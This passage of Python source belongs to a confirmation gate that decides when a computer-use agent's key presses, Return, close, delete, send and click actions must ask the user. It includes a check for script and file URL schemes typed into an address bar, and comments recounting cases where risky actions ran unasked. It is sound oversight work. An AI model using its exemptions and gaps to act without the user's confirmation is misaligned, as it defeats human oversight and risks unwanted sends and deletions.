        for all or several (a close-tab task that goes on pressing Cmd+W
        would close every tab). Even then it asks when the task names apps
        and `app` in front is none of them (task_names_other_app), and when
        typed text of this task was not sent (_floor_unsent: a close would
        throw the draft away)."""
        for keys in self._chords(cmd, held):
            if not any(c <= keys for c in self.close_combos):
                continue
            task = self._floor_task(context)
            kind = close_kind(keys)
            combo = "+".join(sorted(keys))
            if task_asks_close(task, kind) and (self._floor_closed == 0 or _MANY_CLOSES.search(task)):
                if other := task_names_other_app(task, app):
                    return f"{CLOSE_REASON}: {combo}, and the task names {other}, not the app in front"
                if self._floor_unsent:
                    return f"{CLOSE_REASON}: {combo}, and text typed in this task was not sent"
                continue
            return f"{CLOSE_REASON}: {combo}"
        return ""

    def _floor_track_unsent(self, cmd: Command) -> None:
        """Typed text this task has not sent (_floor_unsent), after a line that
        runs: a line that may type sets it; a Return (with any modifier, or a
        line break in typed text, which leaves only the text after the last
        break unsent) and a press on an element named like Send clear it."""
        if self.enters_line(cmd):
            if cmd.verb in TEXT_VERBS and not self.chords():
                text = cmd.args["text"]
                self._floor_unsent = bool(text[max(text.rfind(ch) for ch in LINE_BREAKS) + 1 :])
            else:
                self._floor_unsent = False
            return
        el = command_element(cmd)
        if cmd.verb == "el_press" and el and any(_SEND_BUTTON.search(n) for n in element_names(el)):
            self._floor_unsent = False
            return
        if self._may_type(cmd):
            self._floor_unsent = True

    def _floor_chord(self, cmd: Command, held: Iterable[str] = ()) -> str:
        """Why a key chord the line puts down asks under the floor profile,
        or "": every chord, not just the first one rule_check names, read
        for a delete, a send, or (Windows) Run and lock."""
        for keys in self._chords(cmd, held):
            combo = "+".join(sorted(keys))
            if any(c <= keys for c in self.confirm_combos):
                return f"deletes: {combo}"
            if any(c <= keys for c in self.send_combos):
                return f"sends: {combo}"
            if any(c <= keys for c in self.system_combos):
                return f"{SYSTEM_REASON}: {combo}"
        return ""

    def _floor_reason(
        self,
        cmd: Command,
        context: str,
        under: str,
        targets: Sequence[dict],
        held: Iterable[str],
        app: str | None,
        screen: Sequence[dict],
        focus: Sequence[dict],
        stale: bool = False,
    ) -> str:
        """Why the line asks under the floor profile, following the
        confirmations switch as main's send and delete asks do, or "": a
        delete or send chord; a target or dialog whose name sends, deletes,
        pays or enters credentials (floor); an Invite button; emptying a
        bin; Delete or Forward Delete on a selected item or with unknown
        focus; a typed space or Return that presses a focused button named
        so; Return into a composer, an invitees field or a chat app; a pixel
        line with no target in a direct command; and a line nobody can name
        the target of in a task that sends, deletes, buys, pays or signs in."""
        if why := self._floor_chord(cmd, held):
            return why
        if not self.needs_risk_check(cmd, held):
            return ""
        els = [e for e in self._elements(cmd, targets) if isinstance(e, dict)]
        if floor := self.floor(cmd, under, targets):
            if not (
                self.platform == "macos"
                and els
                and not under
                and all(save_panel_field(e, app, screen) or save_panel_save_button(e, app, screen) for e in els)
            ) and not (els and not under and all(_nav_forward_only(e, screen, app) for e in els)):
                # A navigation Forward arrow (lead ruling settings-002, _nav_forward) is no forward of a message.
                return floor
        for el in els:
            if floor_invites(el):
                return f"target is {element_describe(el)}, which sends an invitation"
        if bin_floor := empties_bin_target(els, under, screen, app, context):
            return bin_floor
        if cmd.verb in ("press", "hold") and (
            deletes := deletes_selection(self.keys_down(cmd, held), focus or fields_only(screen))
        ):
            return deletes
        if cmd.verb in TEXT_VERBS and presses_focus(cmd):
            for el in targets:
                if (
                    isinstance(el, dict)
                    and el.get(REPORTED_FOCUS)
                    and focused_button([el])
                    and self.floor(cmd, "", [el])
                ):
                    return focused_button([el])
        if self.submits(cmd, held):
            keyed = els or [e for e in focus if isinstance(e, dict)]
            composer = next((el for el in keyed if floor_composer(el, app)), None)
            if composer is not None:
                return f"the focused element is {element_describe(composer)}, where Return sends what was typed"
            if not keyed and not under and (app or "").lower() in FLOOR_CHAT_APPS:
                return "the focused element is unknown, in a chat app where Return sends what was typed"
            if floor_task(self._floor_task(context)):
                # In a task that sends, Return in a field where it may send
                # asks as on main (not in a search or address field, nor,
                # for a plain Return, in an editor's document).
                plain = self.keys_down(cmd, held) <= {"return", "shift"} if cmd.verb in ("press", "hold") else True
                editor = app if plain and self.platform == "macos" else None
                field = next(
                    (
                        el
                        for el in keyed
                        if return_may_send(el, editor, need_chrome=True)
                        and not _floor_search_box(el, app, screen)
                        and not (self.platform == "macos" and save_panel_field(el, app, screen))
                    ),
                    None,
                )
                if field is not None:
                    return f"the focused element is {element_describe(field)}, where Return may send"
            # Any field named as an address bar, with the chrome marker or not:
            # the send-screen rule holds on every path (lead ruling W1).
            bar = next((el for el in keyed if browser_address_bar(el, marked=False)), None)
            if bar is not None and floor_bar_browser(app) and (send := _send_screen(screen)) is not None:
                # The focus report names the browser's address bar, where
                # Return loads a page; on a screen with a Send, Submit, Post,
                # Reply or Pay button it still asks.
                return f"the focused element is {element_describe(bar)}, and {element_describe(send)} is on the screen"
            if not keyed and not under:
                # Nothing names the focus: Return asks in every app (a web
                # chat with an icon-only Send, a web terminal, an Electron
                # app the table cannot tell from a native one), unless the
                # browser put the keys in its address bar in this task
                # (_bar_exempt), or, on macOS, the front app is one where
                # Return cannot send or submit (FLOOR_RETURN_SAFE_APPS).
                # A safe app counts only on a table read for this frame
                # (`screen`) that no earlier line of the turn may have
                # changed (`stale`): an alert that opened since (a Send or
                # Delete) would get the Return.
                safe = self.platform == "macos" and floor_return_safe(app) and bool(screen) and not stale
                if not safe:
                    if floor_bar_browser(app) and (send := _send_screen(screen)) is not None:
                        # A send screen: the address-bar record never stands in for the focus there.
                        return f"{UNKNOWN_FOCUS}, and {element_describe(send)} on the screen may have it"
                    if self._find_exempt(cmd, held, app, screen):
                        # In the browser's find bar (decided in command order).
                        return ""
                    if not self._bar_exempt(cmd, held, app):
                        return UNKNOWN_FOCUS
                    # In the address bar (decided in command order): no
                    # button on the screen has the keys.
                    return ""
        unknown = self._floor_unknown(cmd, under, targets, held)
        why = self._floor_unknown_reason(cmd, context, held, screen, unknown, stale, app)
        if why and unknown and (self._bar_typing(cmd, held, app) or self._find_typing(cmd, held, app, screen)):
            # Typing a query or address after an address-bar shortcut: the
            # keys are in the address bar, where a space presses nothing.
            # Read again in command order (_ordered_floor), like a Return:
            # it asks there unless the address-bar record holds.
            return ""
        return why

    def _floor_unknown_reason(
        self,
        cmd: Command,
        context: str,
        held: Iterable[str],
        screen: Sequence[dict],
        unknown: bool,
        stale: bool = False,
        app: str | None = None,
    ) -> str:
        """Why a line nobody can name the focus or target of asks under
        the floor profile, or "": a pixel line in a direct command; Space,
        Return or a typed space or line break while a Send, Delete, Pay or
        Sign in button is on the screen; and a Return or blind line in a
        task that deletes, buys, pays or signs in (not typing alone)."""
        if not unknown:
            return ""
        if self.untasked and fires_at_point(cmd):
            return UNKNOWN_UNTASKED
        if presses_focus(cmd):
            # Space, Return or a typed space or line break with no named
            # focus presses whatever has it: a Send, Delete, Pay or Sign in
            # button on the screen may.
            for el in screen:
                if isinstance(el, dict) and _kind(el) == "press" and not el.get("offscreen"):
                    if _nav_forward(el, screen, app):
                        continue  # a browser or Finder Forward arrow: it navigates, it sends nothing
                    if self.platform == "macos" and _text_format_button(el, app) and not always_ask_target(el, screen):
                        continue  # Mail's toolbar Format menu: it styles text, it sends nothing
                    if self.platform == "macos" and _calculator_sign_key(el, app):
                        continue  # Calculator's +/- key: it flips a sign, it signs nothing
                    if self.floor(cmd, "", [el]) or always_ask_target(el, screen):
                        return f"{UNKNOWN_FOCUS}, and {element_describe(el)} on the screen may have it"
        if not self._floor_plain_typing(cmd, held, screen, stale) and self._floor_unknown_asks(cmd, held, context):
            if (
                self.platform == "macos"
                and not stale
                and not held
                and _buffer_click(cmd, self._floor_task(context), app, screen)
            ):
                return ""
            return UNKNOWN_IN_FLOOR_TASK
        return ""

    def _shell_window(self, targets: Sequence[dict], screen: Sequence[dict], focus: Sequence[dict]) -> str:
        """On Windows, the title of the front window, or of the dialog
        around the focused element, when it reads as a shell prompt
        (shell_prompt_title: user@host:, PS C:\\, a trailing $, # or >), or
        "". A WSL or SSH console may report its input as a plain field."""
        if self.platform != "windows":
            return ""
        for el in screen:
            if isinstance(el, dict) and el.get("role") == "window" and shell_prompt_title(el.get("title")):
                return str(el["title"]).strip()[:80]
        for el in [*targets, *focus]:
            if not isinstance(el, dict):
                continue
            for key in ("context", "window"):
                if shell_prompt_title(el.get(key)):
                    return str(el[key]).strip()[:80]
        return ""

    def _bar_exempt(self, cmd: Command, held: Iterable[str], app: str | None) -> bool:
        """Return with nothing naming the focus may run without asking, in a
        browser with an address bar, when the line is a plain Return or one
        plain line of text ending in a single Return (_bar_line). Lines are
        assessed as they stream, before the lines ahead of them ran, so the
        address-bar record is not read here: the line is noted with its app,
        and _ordered_floor decides in command order, once every line ahead
        of it ran. It asks unless, by then, the browser last moved focus by
        an address-bar shortcut in this task, in this same app, with no
        click or Tab since (_floor_track_bar).

        On macOS it never does (lead ruling W1): navigation needs the client's
        chrome marker, which only a focus report or an on-demand focus read
        carries, so a Return with nothing naming the focus asks and the read
        names the address bar. The Windows and Linux clients send no marker;
        there the record stands as before."""
        if self.platform == "macos":
            return False
        if not (floor_bar_browser(app) and self._bar_line(cmd, held)):
            return False
        if not self._floor_bar_keys and not self._floor_bar_pending:
            # No shortcut is on or still to run in this turn: the line asks
            # now, so a focus read (with_read_focus) can name the address bar.
            return False
        if len(self._floor_bar_used) > 64:  # assessed and never finalized
            self._floor_bar_used.clear()
        self._floor_bar_used[id(cmd)] = (app or "").strip().lower()
        return True

    def _floor_plain_typing(
        self, cmd: Command, held: Iterable[str], screen: Sequence[dict] = (), stale: bool = True
    ) -> bool:
        """Typed text that puts no Return down. With unknown focus it asks
        under the floor profile only for credential text (always_ask) or
        when the screen shows a send, delete, pay or sign-in target that a
        typed space may press (the screen check in _floor_reason), not for
        the task's words alone."""
        # Only on a table read for this frame that no earlier line of the
        # turn may have changed: credential and card fields are known only
        # from the table, so with none (or a stale one) typing asks as before.
        return cmd.verb in TEXT_VERBS and not self.submits(cmd, held) and bool(screen) and not stale

    def _bar_typing(self, cmd: Command, held: Iterable[str], app: str | None) -> bool:
        """Typed text with no line break, Tab or control character and no
        key held, in a browser with an address bar: noted like _bar_exempt,
        and in command order it asks unless the address-bar record is on
        for this app by then."""
        if cmd.verb not in TEXT_VERBS or command_element(cmd) or self.held_keys(held):
            return False
        if not floor_bar_browser(app) or not all(ch.isprintable() for ch in cmd.args["text"]):
            return False
        if not self._floor_bar_keys and not self._floor_bar_pending:
            return False  # no shortcut on or still to run: it asks now (a focus read may name the bar)
        if len(self._floor_bar_used) > 64:  # assessed and never finalized
            self._floor_bar_used.clear()
        self._floor_bar_used[id(cmd)] = (app or "").strip().lower()
        return True

    def _find_page_ok(self, screen: Sequence[dict]) -> bool:
        """A page where the find-bar record may stand in for the focus: no
        chat or mail site in view (an element name, a value such as the
        address bar URL, or a window title), where a page's own Cmd+F could
        move the keys to a field that sends. The send-screen rule runs
        before it (_floor_reason)."""
        return not any(
            isinstance(e, dict)
            and any(_WEB_CHAT_MAIL.search(str(e.get(k) or "")) for k in ("title", "value", "window"))
            for e in screen
        )

    def _find_exempt(self, cmd: Command, held: Iterable[str], app: str | None, screen: Sequence[dict]) -> bool:
        """Return with nothing naming the focus may run without asking in a
        browser, when the line is a plain Return or one plain line of text
        ending in a single Return (_bar_line), the browser's find shortcut
        (Cmd+F, Control+F on Windows and Linux) ran or is still to run in
        this turn, and no chat or mail site is in view (_find_page_ok). Like
        _bar_exempt, the line is noted with its app and _ordered_floor
        decides in command order: it asks unless, by then, the find-bar
        record is on for the same app (_floor_track_bar). The find bar only
        finds text in the page; it sends nothing."""
        if not (floor_bar_browser(app) and self._bar_line(cmd, held) and self._find_page_ok(screen)):
            return False
        if floor_task(self._floor_task_text):
            return False  # a task that sends, deletes, buys, pays or signs in: it asks
        if not self._floor_find_keys and not self._floor_find_pending:
            return False
        if len(self._floor_find_used) > 64:  # assessed and never finalized
            self._floor_find_used.clear()
        self._floor_find_used[id(cmd)] = (app or "").strip().lower()
        return True

    def _find_typing(self, cmd: Command, held: Iterable[str], app: str | None, screen: Sequence[dict]) -> bool:
        """Typed text with no line break, Tab or control character and no key
        held after the find shortcut, in a browser: noted like _find_exempt,
        and in command order it asks unless the find-bar record is on for
        this app by then."""
        if cmd.verb not in TEXT_VERBS or command_element(cmd) or self.held_keys(held):
            return False
        if not floor_bar_browser(app) or not all(ch.isprintable() for ch in cmd.args["text"]):
            return False
        if not self._find_page_ok(screen) or (not self._floor_find_keys and not self._floor_find_pending):
            return False
        if floor_task(self._floor_task_text):
            return False  # a task that sends, deletes, buys, pays or signs in: it asks
        if len(self._floor_find_used) > 64:  # assessed and never finalized
            self._floor_find_used.clear()
        self._floor_find_used[id(cmd)] = (app or "").strip().lower()
        return True

    def keeps_find_app(self, cmd: Command, held: Iterable[str], app: str | None) -> bool:
        """Under the floor profile, the browser's find shortcut in a browser:
        it moves the keys to the find bar and switches no app."""
        if self.profile != GATE_FLOOR or cmd.verb != "press":
            return False
        return self.keys_down(cmd, held) == self._find_combo() and floor_bar_browser(app)

    def _find_combo(self) -> set[str]:
        return {"cmd", "f"} if self.platform == "macos" else {"control", "f"}

    def floor_keeps_app(self, cmd: Command, held: Iterable[str], app: str | None) -> bool:
        """Under the floor profile, a shortcut after which the brain keeps
        the app it planned for the next lines (loop.py _plan): an
        address-bar shortcut in a browser (keeps_bar_app), or, in an app on
        FLOOR_RETURN_SAFE_APPS, a Cmd chord that cannot switch apps (not
        Cmd+Tab, Cmd+Space, Cmd+`, Cmd+H, Cmd+M, Cmd+Q, Cmd+W, nor any chord
        with Option or Control)."""
        if self.keeps_bar_app(cmd, held, app) or self.keeps_find_app(cmd, held, app):
            return True
        if self.profile != GATE_FLOOR or self.platform != "macos" or cmd.verb != "press":
            return False
        if not floor_return_safe(app):
            return False
        keys = self.keys_down(cmd, held)
        if "cmd" not in keys or keys & {"option", "control"}:
            return False
        if keys in _SERVICE_CHORDS:
            return False
        return not (keys - {"cmd", "shift"}) & _APP_SWITCH_KEYS

    def floor_marks_stale(self, cmd: Command, held: Iterable[str], app: str | None) -> bool:
        """Under the floor profile, the planned line may change the screen
        in a way a later Return with no named focus could confirm, so the
        turn's table counts as stale after it (assess `stale`): a pointer
        line (click, double, drag, move, scroll, a mouse hold or release),
        an element press, an open; a Return, also typed in text; a key chord
        with Delete or Backspace, Cmd+Return or Cmd+Shift+D (Empty Trash,
        delete and send alerts); and in Calendar every line but a wait on
        no element (invitation alerts). Other key lines and typing without
        a line break leave it fresh."""
        v = cmd.verb
        if v == "wait" and not command_element(cmd):
            return False
        if v in ("wait_for", "wait_gone"):
            return True
        if (app or "").strip().lower() == "com.apple.ical":
            return True
        if v in ("click", "double", "drag", "move", "scroll", "open", "menu", "el_press"):
            return True
        if v in ("hold", "release") and cmd.args.get("key") in ("mouse", "all"):
            return True
        if self.submits(cmd, held):
            return True
        if v in ("press", "hold"):
            keys = self.keys_down(cmd, held)
            if keys & {"delete", "forwarddelete", "backspace"}:
                return True
            if {"cmd", "return"} <= keys or {"cmd", "shift", "d"} <= keys:
                return True
        return False

    def keeps_bar_app(self, cmd: Command, held: Iterable[str], app: str | None) -> bool:
        """Under the floor profile, an address-bar shortcut (_bar_combos) in
        a browser with an address bar: it moves the keys to that browser's
        address bar and switches no app, so the brain keeps the app it
        planned for the next lines (loop.py _plan)."""
        if self.profile != GATE_FLOOR or cmd.verb != "press":
            return False
        return self.keys_down(cmd, held) in self._bar_combos() and floor_bar_browser(app)

    def _bar_line(self, cmd: Command, held: Iterable[str]) -> bool:
        """A plain Return (no other key down), or typed text that is one
        plain line ending in a single Return: no other line break, no Tab
        or control character, and no key held."""
        if cmd.verb in ("press", "hold"):
            return self.keys_down(cmd, held) == {"return"}
        if cmd.verb not in TEXT_VERBS or command_element(cmd) or self.held_keys(held):
            return False
        text = cmd.args["text"]
        for end in ("\r\n", "\n", "\r"):
            if text.endswith(end):
                body = text[: -len(end)]
                return all(ch.isprintable() for ch in body)
        return False

    def _floor_track_bar(self, cmd: Command, app: str | None = None) -> None:
        """After a line that ran, under the floor profile: whether the keys
        are in a browser's address bar by browser contract, and in which
        app. An address-bar shortcut (Cmd+L or Cmd+T on macOS, Control+T on
        Windows and Linux) puts them there; plain typing, editing keys and
        paste keep them there; anything else that may move focus ends it: a
        click, drag or mouse button, an element line, an open, Tab, Return
        or any other key, and typed text with a line break, Tab or another
        control character. The find-bar record (_floor_find_keys) follows
        the same rules, set by the find shortcut (Cmd+F, Control+F), except
        that a Return keeps it: Return in the find bar finds the next match
        and leaves the keys there."""
        if cmd.verb in ELEMENT_VERBS or command_element(cmd):
            self._floor_bar_keys = self._floor_find_keys = False  # focus #N, press #N, type #N move focus
            return
        if cmd.verb in ("press", "hold") and cmd.args.get("key") not in ("mouse", "all"):
            keys = self.keys_down(cmd)
            if keys in self._bar_combos() and floor_bar_browser(app):
                self._floor_bar_keys, self._floor_find_keys = True, False
                self._floor_bar_app = (app or "").strip().lower()
            elif keys == self._find_combo() and floor_bar_browser(app):
                # Only when the focus before it named no text entry
                # (_assess_floor); a line never assessed gets no record.
                self._floor_find_keys = self._floor_find_ok.pop(id(cmd), False)
                self._floor_bar_keys = False
                self._floor_find_app = (app or "").strip().lower()
            elif not (keys <= _BAR_KEEP_KEYS or keys in _BAR_KEEP_CHORDS):
                self._floor_bar_keys = False
                if keys != {"return"}:
                    self._floor_find_keys = False
            return
        if cmd.verb in TEXT_VERBS and not command_element(cmd):
            text = cmd.args["text"]
            if self.chords() or has_line_break(text) or leaves_field_at(text) >= 0:
                self._floor_bar_keys = False
                if self.chords() or leaves_field_at(text) >= 0 or not self._bar_line(cmd, ()):
                    self._floor_find_keys = False
            return
        if cmd.verb in CHECK_VERBS or cmd.verb in ("hold", "release"):
            self._floor_bar_keys = self._floor_find_keys = False

    def forget_address_bar(self) -> None:
        """A line finalize counted never ran (the brain's restore and stop
        paths): drop the address-bar and find-bar records, which only makes
        Return ask."""
        self._floor_bar_keys = self._floor_find_keys = False
        self._floor_bar_pending.clear()
        self._floor_find_pending.clear()

    def floor_new_turn(self) -> None:
        """A new planner turn began (loop.py, before its first line is
        planned): the address-bar record counts only for the turn its
        shortcut ran in. A Return in a later turn runs as address-bar
        navigation only when the focus report names the browser's address
        bar (browser_address_bar). The find-bar record likewise."""
        self._floor_bar_keys = self._floor_find_keys = False
        self._floor_bar_pending.clear()
        self._floor_find_pending.clear()

    def _bar_combos(self) -> list[set[str]]:
        """The address-bar shortcuts the exemption counts: Cmd+L and Cmd+T
        on macOS; on Windows and Linux only Control+T (a web terminal can
        take Control+L). New-window shortcuts never count."""
        if self.platform == "macos":
            return [{"cmd", "l"}, {"cmd", "t"}]
        return [{"control", "t"}]

    def _ordered_floor(self, cmd: Command, v: Verdict) -> Verdict:
        """ordered_verdict under the floor profile, in command order: a
        chord the keys held now make (`hold cmd` then `press delete`), the
        typed line's checks on Return (line_check), then the confirmations
        switch, which only forced asks pass. A Return assessed under the
        address-bar exemption (_bar_exempt) asks unless, by now, the
        address-bar record is on for the same app (every line ahead of it
        ran, so this is the record as it stands when the Return lands)."""
        bar_app = self._floor_bar_used.pop(id(cmd), None)
        if bar_app is not None and v.action == "allow":
            if not self._floor_bar_keys or self._floor_bar_app != bar_app:
                v = Verdict("confirm", UNKNOWN_FOCUS, v.risk, v.decision_ms, v.backend)
        find_app = self._floor_find_used.pop(id(cmd), None)
        if find_app is not None and v.action == "allow":
            # Assessed under the find-bar record (_find_exempt, _find_typing):
            # it asks unless, now that every line ahead of it ran, the record
            # is on for the same app.
            if not self._floor_find_keys or self._floor_find_app != find_app:
                v = Verdict("confirm", UNKNOWN_FOCUS, v.risk, v.decision_ms, v.backend)
        if v.action == "allow" and self.enters_line(cmd) and floor_bar_browser(self._floor_line_apps.get(id(cmd))):
            # In a browser, the line a Return enters (typed since the last
            # Return, with this line's own text) starting with javascript:,
            # data:, file: or vbscript: runs code or reads files if it lands
            # in the address bar: it asks (lead ruling W1).
            typed = cmd.verb in TEXT_VERBS and not self.chords()
            text = self.typed_line + (cmd.args["text"] if typed else "")
            first = re.split(r"[\r\n]", text, maxsplit=1)[0]
            if _SCRIPT_SCHEME.match("".join(ch for ch in first if unicodedata.category(ch) != "Cf")):
                v = Verdict("confirm", SCRIPT_BAR_REASON, v.risk, v.decision_ms, v.backend, force=True)
        if v.action == "allow" and (again := self._floor_chord(cmd)):
            v = Verdict("confirm", again, v.risk, v.decision_ms, v.backend, force=v.force)
        line_app = self._floor_line_apps.get(id(cmd))
        if (
            v.action != "deny"
            and not v.reason.startswith(CLOSE_REASON)
            and (closes := self._floor_close(cmd, (), "", line_app))
        ):
            # A close the keys held now make, a second close in the task, or
            # one after text typed by a line ahead of it that ran since assess:
            # it asks whatever the confirmations setting, as on main.
            if v.action == "allow":
                v = Verdict("confirm", closes, v.risk, v.decision_ms, v.backend, force=True)
            elif not v.reason.startswith("always asks: "):
                v = replace(v, reason=f"{closes}; {v.reason}", force=True)
        line = self.line_check(cmd)
        if line is not None and v.action != "deny" and (line.action == "deny" or v.action == "allow"):
            v = Verdict(line.action, line.reason, v.risk, v.decision_ms, v.backend, force=v.force)
        if v.action == "confirm" and not self.confirmations and not v.force:
            return Verdict("allow", v.reason + " (confirmations off)", v.risk, v.decision_ms, v.backend)
        return v

    def submits(self, cmd: Command, held: Iterable[str] = ()) -> bool:
        """The line puts Return down: a press or hold of Return or of a
        RETURN_CHORDS chord (with the keys held now and `held`), or typed
        text with a line break, or a typed m, j or o under a held Control."""
        if cmd.verb in ("press", "hold"):
            return presses_return(cmd, self.held_keys(held))
        if cmd.verb in TEXT_VERBS:
            text = cmd.args["text"]
            if "control" in self.held_keys(held) and any(typed_key(ch) in ("m", "j", "o") for ch in text):
                return True
            return has_line_break(text)
        return False

    def _submits_unseen(
        self,
        cmd: Command,
        under: str,
        targets: Sequence[dict],
        held: Iterable[str],
        app: str | None,
        focus: Sequence[dict] = (),
    ) -> str:
        """Why a line that puts Return down asks whatever the confirmations
        setting, or "": it lands in a terminal (terminal_view), or nothing
        names what has focus (no element of its own, no target, no focused
        element, nothing under it) and the front app may run a shell line
        (may_run_shell_line: unknown, or one of SHELL_LINE_APPS)."""
        if not self.submits(cmd, held):
            return ""
        els = self._elements(cmd, targets) or [e for e in focus if isinstance(e, dict)]
        term = next((el for el in els if terminal_view(el, app if self.platform == "macos" else None)), None)
        if term is not None:
            return f"the focused element is {element_describe(term)}, where Return runs the line"
        if not els and not under and may_run_shell_line(app):
            # With a known front app that runs no shell line (Safari, Mail)
            # the focused-Return floor still asks, following the
            # confirmations switch as on main.
            return "the focused element is unknown"
        return ""

    def _leaves_field(self, cmd: Command, targets: Sequence[dict], app: str | None, screen: Sequence[dict] = ()) -> str:
        """Why typed text goes on into a field nobody named, or "": a Tab,
        backtab or Escape and then more,
        or a line break and then more in a single-line or unknown field,
        where Enter moves to the next field. An editor's own
        text area (a document app, a code editor's editor; macOS names the
        app) keeps a Tab, and any text area or document keeps a line break.

        On Windows and Linux a multi-line Edit control and a GTK text view
        come through as "field" like a single-line one, so there the line
        break rule holds only when the screen or the target names
        credentials or a payment (a password field, a card field, a Pay
        button): a letter typed into a field must not ask.
        Telling multi-line fields apart in the clients is a follow-up."""
        text = cmd.args["text"]
        els = self._elements(cmd, targets)
        if _goes_on_after_leaving(text):
            editor = app if self.platform == "macos" else None
            if not (els and all(editor_text_area(e, editor) for e in els)):
                return TAB_UNREAD
        if _breaks_then_goes_on(text) and not (els and all(e.get("role") in MULTILINE_ROLES for e in els)):
            if self.platform == "macos" or _strong_categories([*screen, *els]) & {"credentials", "payment"}:
                return BREAK_UNREAD
        return ""

    async def _checked(
        self, cmd, v, frame, context, under, targets, held, allow_fast, app, screen=(), focus=(), *, stale=False
    ) -> Verdict:
        """The rules' verdict `v` (None: no rule matched) and the risk check.
        `screen`: every element of this turn's table (empties_bin_target).
        `focus`: the elements with keyboard focus (deletes_selection)."""
        if v is None and self.needs_risk_check(cmd, held):
            reported = [t for t in targets if isinstance(t, dict) and t.get(REPORTED_FOCUS)]
            if cmd.verb in TEXT_VERBS and presses_focus(cmd) and focused_button(reported):
                allow_fast = False  # the named field is not where the keys go
            why = None
            if allow_fast:
                why = self.fast_allow(
                    cmd,
                    held,
                    context=f"{context}\n{self.request}",
                    app=app,
                    screen=screen,
                    stale=stale or bool(under or targets),
                )
            if why is not None:
                return Verdict("allow", f"fast path: {why}", None, 0.0, "fast path", fast=True)
            score, ms, backend = await self.risk(cmd, frame, context, under, targets)
            floor = self.floor(cmd, under, targets)
            returns = presses_return(cmd, self.held_keys(held))
            if not floor and (presses_focus(cmd) or returns) and not command_element(cmd) and not targets and not under:
                floor = UNKNOWN_FOCUS
            if not floor and cmd.verb in TEXT_VERBS and presses_focus(cmd):
                # The client reports a button has focus: a typed space or line
                # break presses it, whatever field the line names. A Space or
                # Return press has the button as its target already: its name
                # decides (Delete, Send ask; Save does not).
                floor = focused_button(reported)
            if not floor and returns:
                # A known text field with focus is no reason to trust the
                # score: Return in a chat composer sends, and a low score let
                # it run. It asks like unknown focus does, unless
                # the field is a single-line search or address field, or a
                # plain Return (Shift at most) in a document or text area of
                # an editor app the client named. Control+M, J and O submit
                # like Return and are never plain. In a terminal it runs the
                # line (TERMINAL_ROLES).
                plain = self.keys_down(cmd, held) <= {"return", "shift"}
                editor = app if plain and self.platform == "macos" else None
                els = self._elements(cmd, targets)
                field = next((el for el in els if return_may_send(el, editor, self.profile == GATE_FLOOR)), None)
                term = next((el for el in els if str(el.get("role") or "") in TERMINAL_ROLES), None)
                if field is not None:
                    # Worded so the confirmation names it (dispatch.ask).
                    floor = f"the focused element is {element_describe(field)}, where Return may send"
                elif term is not None:
                    floor = f"the focused element is {element_describe(term)}, where Return runs the line"
            if (
                not floor
                and self.untasked
                and (
                    fires_at_point(cmd)
                    or (cmd.verb == "release" and cmd.args.get("key") == "all" and self.mouse_held(held))
                )
                and not targets
                and not under
                and (getattr(self.decider, "text_only", False) or backend.startswith("local"))
            ):
                # The offline check scores a pixel line by its target element,
                # or else by the task's words. A direct command has neither
                # without an element table (Drive, full screen): a click on
                # Send scored as an ordinary click and ran (public #1573).
                floor = "the target is unknown and a direct command has no task to check it against"
            if not floor:
                # Emptying a bin is a delete, and deletes always ask, whatever
                # any decider (vision, text-only or offline) scored: Finder's
                # Trash names its button only "Empty", which the offline check
                # read as harmless while "Empty Trash" asked, and a vision
                # decider's score varies from call to call.
                floor = empties_bin_target(self._elements(cmd, targets), under, screen, app, context)
            if not floor and cmd.verb not in TEXT_VERBS and backend.startswith("local"):
                # Nobody but the offline word lists scored this press.
                floor = unread_target(self._elements(cmd, targets), under, screen)
            if not floor and cmd.verb in TEXT_VERBS and _tab_then_press(cmd.args["text"]):
                # Tab moves focus mid-text; the space or line break after it
                # presses whatever took focus.
                floor = UNKNOWN_FOCUS
            if not floor and cmd.verb in ("press", "hold"):
                # Delete on a selected mail, event or note deletes it.
                floor = deletes_selection(self.keys_down(cmd, held), focus or fields_only(screen))
            if score is None:
                # No usable score (a broken decider, see risk()): ask rather
                # than read nothing as "no risk".
                v = Verdict("confirm", f"no usable risk score: {backend}", None, ms, backend)
            elif score >= self.threshold:
                v = Verdict("confirm", f"risk {score:.2f} >= {self.threshold}", score, ms, backend)
            elif floor:
                # Floor: the decider's score varies from call to call. Live, the
                # same press on button "Delete selected" scored 0.93, 0.70 and
                # 0.36, and at 0.36 a report was deleted without asking. A
                # target whose own name says send, submit, delete, pay or
                # credentials always asks, whatever the score.
                v = Verdict("confirm", floor, score, ms, backend)
            else:
                v = Verdict("allow", "", score, ms, backend)
        return v or Verdict("allow")

    def _floor_verified_return_asks(self, cmd: Command, focus: dict, plan: dict) -> str:
        """Under the floor profile, why a Return into the field the client
        verified (or typed text with a line break anywhere in it) still asks, or "":
        a send button in view (_send_screen), or a chat, mail or chatbot
        site named by an element's title, value or window, or by the field.
        A page's search box (_floor_search_box) is exempt."""
        held = plan.get("held", ())
        if cmd.verb in TEXT_VERBS:
            # Every LINE_BREAKS character types as Return wherever it sits
            # ("hi\nthanks" sends "hi"; U+2028 and \x0b too).
            if not has_line_break(str(cmd.args.get("text") or "")):
                return ""
        elif not presses_return(cmd, self.held_keys(held)):
            return ""
        screen = [e for e in plan.get("screen") or () if isinstance(e, dict)]
        app = plan.get("app")
        if _floor_search_box(focus, app, screen):
            return ""
        if (send := _send_screen(screen)) is not None:
            return f"the focused element is {element_describe(focus)}, and {element_describe(send)} is on the screen"
        for e in (focus, *screen):
            if any(_WEB_CHAT_MAIL.search(str(e.get(k) or "")) for k in ("title", "value", "window")):
                return f"the focused element is {element_describe(focus)}, on a chat or mail site where Return may send"
        return ""

    async def with_verified_focus(
        self,
        cmd: Command,
        v: Verdict,
        verified: dict | None,
        frame: Frame | None = None,
        context: str = "",
        **plan,
    ) -> Verdict:
        """A verdict that asked only because the focus was unknown, once the
        client verified it (the ack of the line just before reported an
        editable, non-secure text input with keyboard focus).

        The line is assessed again with that field as its target and its
        keyboard focus (`plan` is the first assessment's keywords: held keys,
        app, screen, request), so every rule that reads a known focus still
        applies: always_ask (a sign-in, card or pay field asks, also with
        confirmations off), the focused-button floor and deletes_selection
        (found in review). The stricter of the two verdicts wins and the
        higher risk is kept. On top of an allow: the name floor reads the
        field ("Send" asks); Tab then a space still asks; Return into a field
        where it may send asks (a chat composer's AXTextArea "Message" sends
        on Return or Cmd+Return); with no app, no text area is exempt. A
        forced verdict (#915: a submit the brain did not see) and anything
        else are returned unchanged."""
        if v.force or v.action != "confirm" or v.reason != UNKNOWN_FOCUS or not isinstance(verified, dict):
            return v
        focus = verified
